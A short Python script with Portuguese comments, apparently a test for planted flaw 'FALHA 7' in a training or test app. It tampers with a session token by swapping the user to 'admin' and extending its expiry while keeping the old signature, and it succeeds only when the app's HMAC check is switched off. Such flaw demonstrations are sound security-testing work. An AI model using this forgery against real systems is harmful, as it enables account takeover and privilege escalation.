#!/usr/bin/env python3
"""FALHA 7 — altera um token de sessão (troca o usuário e estende a expiração).

Uso: python3 f7_token.py <token> [--usuario admin] [--horas 24]
Imprime o token adulterado, mantendo a assinatura original (que deixa de bater).
Com FALHA_TOKEN_SEM_HMAC=1 o app aceita; com HMAC o app recusa.
"""
import argparse
import base64
import json
import time


def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


ap = argparse.ArgumentParser()
ap.add_argument("token")
ap.add_argument("--usuario", default="admin")
ap.add_argument("--horas", type=float, default=24)
a = ap.parse_args()

corpo, sig = a.token.split(".", 1)
dados = json.loads(b64d(corpo))
print("original :", dados, "| assinatura:", sig[:16] + "…", flush=True)
dados["u"] = a.usuario
dados["exp"] = int(time.time() + a.horas * 3600)
novo = b64e(json.dumps(dados, separators=(",", ":")).encode()) + "." + sig
print("alterado :", dados)
print(novo)
